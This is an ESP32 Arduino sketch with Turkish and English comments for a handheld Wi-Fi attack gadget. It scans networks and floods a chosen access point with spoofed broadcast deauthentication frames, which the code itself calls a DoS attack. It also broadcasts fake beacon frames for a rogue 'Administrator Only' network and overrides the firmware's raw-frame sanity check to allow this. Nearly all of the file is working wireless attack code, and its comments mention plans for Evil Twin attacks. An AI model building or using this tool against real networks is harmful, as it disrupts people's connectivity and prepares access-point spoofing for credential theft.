// kodun tamamı bana ait değildir. öncelikle bunu söyleyeyim özellikle Deauth Frame kısmındaki çerçeve ve Beacon çerçevesi, 
// https://github.com/mjlee111 tarafından tasarlanmış tamamen onun çerçeveleridir. ben sadece değerlerini kendime göre değiştirdim.

// WARNING ! not all of the code here belongs to me. especially the part about Deauthentication frame and Fake Beacon frame. those are
// both from github user https://github.com/mjlee111 . I only adjusted some variables to fit my use case. if you are the owner and want
// these removed please contact me and I will remove them immediately.

#include <WiFi.h>
#include <esp_wifi.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>

//burayı kendi ekran boyutunuza göre ayarlayabilirsiniz ancak 
// DrawMenu fonksiyonunda da değişiklik yapmanız gerekir
#define SCRN_W  128
#define SCRN_H  64

Adafruit_SSD1306 display(SCRN_W,SCRN_H, &Wire, -1);

// Buttonlar
// Butonları kendi kablolamanıza göre pinlerini değiştirebilirsiniz.
#define BTN_UP 25
#define BTN_DWN 26
#define BTN_SEL 33
#define BTN_BCK 32

int menuIndex = 0;
String mainMenu[] = {"Ag Taramasi","DoS saldirisi","Sahte AP"};
// sahte Ap şu an hiçbir işe yaramıyor ileride güzel bir şey deniycem.
const int mainMenuSize = 3; // ana menüye yeni şeyler eklerseniz bunu artırın.

// Ag taramasi icin degiskenler
String ssidList[24]; // çok yer kaplamaması açısından 24 SSID listelemesini istedim bunu artırıp azaltabilirsiniz.  
int networkCount = 0;
int ssidIndex = 0;
String selectedSSID = "";
uint8_t selectedBSSID [6];
uint8_t broadcast_mac[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};  // bu broadcast yayın bandı hedef
                                                             //  ağdaki herkese paketin iletilmesi 
                                                             // için sabit 255.255.255.255 şeklinde.

// DoS ayarlari
int dosDuration = 60; // saniye cinsinden süre.
bool dosActive = false;
unsigned long dosStartTime = 0;


// bu aşağıdaki komut esp32'nin fabrika çıkışlı halinde yasaklanmış olan bazı ağ çerçevelerinin iletilmesi için.
// normalde bu komutun bir eşi ESP-IDF içinde her esp modeli için biraz daha farklı olacak halde bulunuyor.
// bu komutun çalışması için Arduino IDE içersindeki bazı metin dosyalarında da değişiklik yapmamız gerekşiyor.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg1, int32_t arg2, int32_t arg3) {
    return 0;
}


// button okuma
bool readButton(int pin) {
  static unsigned long lastPress[40] = {0};
  if (digitalRead(pin) == LOW && millis() - lastPress[pin] > 200) {
    lastPress[pin] = millis();
    return true;
  }
  return false;
}

// Menu çizmek için
void drawMenu(String title, String items[], int size, int selectedIndex) {
  const int maxVisible = 6;  // benim ekranım en üst 16 piksel sarı sonrasında 48 piksel mavi 
                             // diye böyle bir menü çizmeyi uygun gördüm. siz değiştirebilirswiniz.
  int firstVisible = selectedIndex - selectedIndex % maxVisible;

  display.clearDisplay();
  display.setTextSize(1);
  display.setTextColor(SSD1306_WHITE);
  display.setCursor(0,0);
  display.println(title);
  display.println("  ");

   for (int i = 0; i < maxVisible; i++) {
    int itemIndex = firstVisible + i;
    if (itemIndex >= size) break;

    if (itemIndex == selectedIndex) {
      display.print("> ");
    } else {
      display.print("  ");
    }
    display.println(items[itemIndex]);
  }
  display.display();
  
}

// Ag taramasi kodu

void scanNetworks() {
  display.clearDisplay();
  display.setCursor(0,0);
  display.println("Taraniyor...");
  display.display();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);

  networkCount = WiFi.scanNetworks();
  if (networkCount > 24) networkCount = 24;

  for (int i = 0; i < networkCount ; i++) {
    ssidList[i] = WiFi.SSID(i);
  }
  ssidIndex = 0;
}

// Ana menuden, ağ seçimi menüsü

void selectNetwork() {
  bool selecting = true;

  while (selecting) {

    drawMenu("SSID listesi",ssidList,networkCount,ssidIndex);


    if (readButton(BTN_UP)) {
      ssidIndex = (ssidIndex -1 + networkCount ) % networkCount;
    }
    if (readButton(BTN_DWN)) {
      ssidIndex = (ssidIndex +1 + networkCount ) % networkCount;
    }
    if (readButton(BTN_SEL)) {
      selectedSSID = ssidList[ssidIndex]; 
      memcpy(selectedBSSID,WiFi.BSSID(ssidIndex),6);
      selecting = false;
    }
    if (readButton(BTN_BCK)) {
      selecting = false;
    }
  }
}

//DoS Menusu
void DoSMenu() {
  bool inMenu = true;

  while(inMenu) {
    String items[3] = {String(dosDuration) + " saniye", "Saldiri baslat", "Geri don"};

    drawMenu("Dos Menusu", items, 3, menuIndex);

    if (readButton(BTN_UP)) {
      menuIndex = (menuIndex -1 +3) % 3;
    }
    if (readButton(BTN_DWN)) {
      menuIndex = (menuIndex +1 +3) % 3;
    }
    // bir aşağıdaki komut 30ar saniyeler şeklinde saldırı süresini uzatmak için. maks 300 saniye (5dk) yaptım siz değiştirebilirsiniz.
    if (readButton(BTN_SEL)) {
      if (menuIndex == 0) {
        dosDuration += 30;
        if (dosDuration > 300) {dosDuration = 60;}
      }
      else if (menuIndex == 1 && selectedSSID != "") {
        DoS();  // burada eğer Ağ seçimi menüsünden bir SSID seçmişseniz o ağı hedef gösterip saldırıyı başlatıyor.
      }
      else if (menuIndex == 2) {inMenu = false;}
    }
    if (readButton(BTN_BCK)) {
      inMenu = false;
    }
  }
}

//Dos saldirisi kodu
void DoS() {
  //simdilik bu kod calismiyor bunu hazırlamam uzun sürecek
  // çalışmaya başladı buradaki kodda Deauthentication çerçevesini bir başkasından aldım.
  dosActive = true;
  dosStartTime = millis();
  

  struct
  {
    uint8_t frame_control[2];
    uint8_t duration[2];
    uint8_t addr1[6];
    uint8_t addr2[6];
    uint8_t addr3[6];
    uint8_t sequence_control[2];
    uint8_t reason_code[2];
  } __attribute__((packed)) deauth_frame;

  deauth_frame.frame_control[0] = 0xC0;  // To DS + From DS + Deauth Frame
  deauth_frame.frame_control[1] = 0x00;
  deauth_frame.duration[0] = 0x00;
  deauth_frame.duration[1] = 0x00;
  memcpy(deauth_frame.addr1, broadcast_mac, 6);    // STA address
  memcpy(deauth_frame.addr2, selectedBSSID, 6);  // AP address
  memcpy(deauth_frame.addr3, selectedBSSID, 6);  // AP address
  deauth_frame.sequence_control[0] = 0x00;
  deauth_frame.sequence_control[1] = 0x00;
  deauth_frame.reason_code[0] = 0x01;  // Reason: Unspecified reason
  deauth_frame.reason_code[1] = 0x00;

  while (dosActive) {
    display.clearDisplay();
    display.setCursor(0,0);
    display.println("DoS: " + selectedSSID);
    display.display();
    //
    // bu komut aslında en önemlisi olabilir. I3E 802.11 standartında ürettiğimiz Deauth çerçevesini sanki kendisi,
    // orijinal erişim noktasıymış gibi bağlı olan her cihaza yayın yapıyor.
    // 
    esp_wifi_80211_tx(WIFI_IF_STA, (uint8_t*)&deauth_frame, sizeof(deauth_frame), false);
    //
    //
    //
    //
    display.setCursor(0,16);
    int timeLeft = dosDuration - ((millis() - dosStartTime) / 1000);
    display.println("Saldirinin bitmesine: " + String(timeLeft) + "s");
    display.display();

    if (readButton(BTN_BCK) || timeLeft <= 0) {
      dosActive = false;
    }
    delay(150); // bunu azaltabilirsiniz benim ekranım biraz yanıp sönüyor o yüzden 150 milisaniye yaptım.
  }
}

// burası sahte erişim noktası yaratmak için fakat şimdilik o erişim noktası bir işe yaramıyor.
void fakeBeacons() {
  bool FBactive = true;
  int FBstarttime = millis();

  const char* ssid_list[] = {"Administrator Only"};  // sahte kablosuz erişim noktanızın (FAKE WAP) adını belirleyin.
                                                     // eğer istersenği "Aministrator only" , "management", "deneme" gibi bir dizi girenbilirsiniz
                                                     // hepsinin çerçevesini yolayacaktır. en fazla kaç elemanlı bir dizi yapabileceğinizi bilmiyorum test etmedim.
                                                     // ilerde Evil Twin saldırısını test etmek için kullanıcam.
  const int ssid_count = sizeof(ssid_list) / sizeof(ssid_list[0]);

  uint8_t broadcast_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  uint8_t my_mac[6];
  esp_wifi_get_mac(WIFI_IF_STA, my_mac);  // kullandığımız esp'nin mac adresini alıyoruz. ilerde bunu her seferinde rastgele yapmasını sağlamayı düşünüyorum.

  // bu kodun bir güzel yanı da eğer isterseniz birden fazla sahte kablosuz erişim noktasını aynı anda yollayabiliyorsunuz. 
  // esp çok güçlü bir kablosuz devre kartı olmadığı için bir takım sorunları yaşıyorum .
  struct BeaconFrame {  // bunu da yine Deauthentication frame tasarlayan adamdan sadece bazı değerleri değiştirerek aldım.
    struct
    {
      uint8_t frame_control[2];
      uint8_t duration[2];
      uint8_t addr1[6];
      uint8_t addr2[6];
      uint8_t addr3[6];
      uint8_t sequence_control[2];

      uint8_t timestamp[8];
      uint8_t beacon_interval[2];
      uint8_t capability_info[2];

      uint8_t tag_number;
      uint8_t tag_length;
      char ssid[32];
    } __attribute__((packed)) frame;

    int length;
  } beacon_frames[4];

  for (int i = 0; i < ssid_count; i++) {
    const char* ssid = ssid_list[i];
    int ssid_len = strlen(ssid);
    memset(&beacon_frames[i], 0, sizeof(beacon_frames[i]));

    auto& frame = beacon_frames[i].frame;

    frame.frame_control[0] = 0x80;
    frame.frame_control[1] = 0x00;
    frame.duration[0] = 0x00;
    frame.duration[1] = 0x00;

    memcpy(frame.addr1, broadcast_mac, 6);
    memcpy(frame.addr2, my_mac, 6);
    memcpy(frame.addr3, my_mac, 6);

    frame.sequence_control[0] = 0x00;
    frame.sequence_control[1] = 0x00;

    memset(frame.timestamp, 0x00, 8);
    frame.beacon_interval[0] = 0x64;
    frame.beacon_interval[1] = 0x00;

    frame.capability_info[0] = 0x01;
    frame.capability_info[1] = 0x04;

    frame.tag_number = 0x00;
    frame.tag_length = ssid_len;
    memcpy(frame.ssid, ssid, ssid_len);

    beacon_frames[i].length = offsetof(typeof(frame), ssid) + ssid_len;
  }

  // burada döngü halinde diziye koyduğunuz tüm sahte SSID isimlerini sırayla yolluyor.
  while (FBactive) {
    display.clearDisplay();
    display.setCursor(0, 0);
    display.println("Sahte AP yollandi");

    for (int i = 0; i < ssid_count; i++) {
      esp_wifi_80211_tx(WIFI_IF_STA, (uint8_t*)&beacon_frames[i].frame, beacon_frames[i].length, false);
    }

    display.setCursor(0, 16);
    display.print("Sonlandirma icin BACK tusuna basin"); // buna bir süre belirlemedim geri butonuna basınca çıkıyor şimdilik.
    display.display();

    if (readButton(BTN_BCK)) {
      FBactive = false;
    }
    delay(50);
    // çok elemanlı ve çok sık paket yollarsam esp'ye zarar vereceğimi düşündüğüm için delay ekledim. eğer pasif veya aktif soğutmanız varsa
    // veya adaha güçlü esp kartlarıyla çaışıyorsanız bu delay değerini düşürmenizi öneririm. tamamen de silebilirsiniz.
  }
}



// karta ilk enerji gelince yapılacaklar.
void setup () {
  Wire.begin(23,22); // ekran için sda ve scl pinleri
  // ben butonları kablolarken esp'nin içinde kendi dirençlerini kullandım. bazı pinler bunu desteklerken bazıları sadece giriş pin'i
  // ve bu pinlere harici dirençler bağlamanız gerekiyor. buna çok değinmeyeceğim ama esp modelinize ve pinlerinize göre değişir.
  // onların diyagramları varsa bakmanız daha iyi olur.
  pinMode(BTN_UP, INPUT_PULLUP);
  pinMode(BTN_DWN, INPUT_PULLUP);
  pinMode(BTN_BCK, INPUT_PULLUP);
  pinMode(BTN_SEL, INPUT_PULLUP);

  Serial.begin(115200);

  if (!display.begin(SSD1306_SWITCHCAPVCC, 0x3C)) {
    Serial.println("ekran çalışamadı");
    for (;;);
  }
  display.clearDisplay();
  display.display();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
}

// ana menüyü çizip artık kontrolleri kullanıcıya bırakıyoruz.
void loop () {
  drawMenu("Ana Menu", mainMenu,mainMenuSize,menuIndex);

  
    if (readButton(BTN_UP)) {
      menuIndex = (menuIndex -1 + mainMenuSize) % mainMenuSize;
    }
    if (readButton(BTN_DWN)) {
      menuIndex = (menuIndex + 1) % mainMenuSize;
    }
    if (readButton(BTN_SEL)) {
      if (menuIndex == 0) {
        scanNetworks(); selectNetwork();
      }
      if (menuIndex == 1) {
        DoSMenu();
      }
      if (menuIndex == 2) {
        fakeBeacons();
      }
      // burada ana menüye daha fazla saldırı türü eklerseniz, onlar için de bu şekilde kodu devam ettirin.
    }
}



